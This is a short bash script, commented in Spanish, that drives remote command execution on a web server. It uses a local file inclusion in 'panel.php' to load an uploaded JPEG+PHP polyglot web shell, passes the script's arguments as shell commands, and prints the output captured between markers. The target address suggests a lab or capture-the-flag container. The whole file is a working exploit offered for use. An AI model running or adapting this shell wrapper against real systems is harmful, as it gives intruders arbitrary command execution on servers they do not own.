#!/bin/bash
# POLYGLOT - ejecución remota vía políglota JPEG+PHP incluido por panel.php (LFI)
curl -sS -b cookies.txt --get \
  --data-urlencode "page=uploads/polyglot_shell.jpg" \
  --data-urlencode "c=$*" \
  "http://172.17.0.2/panel.php" |
  sed -n '/<<<START>>>/,/<<<END>>>/p' | sed '1d;$d'
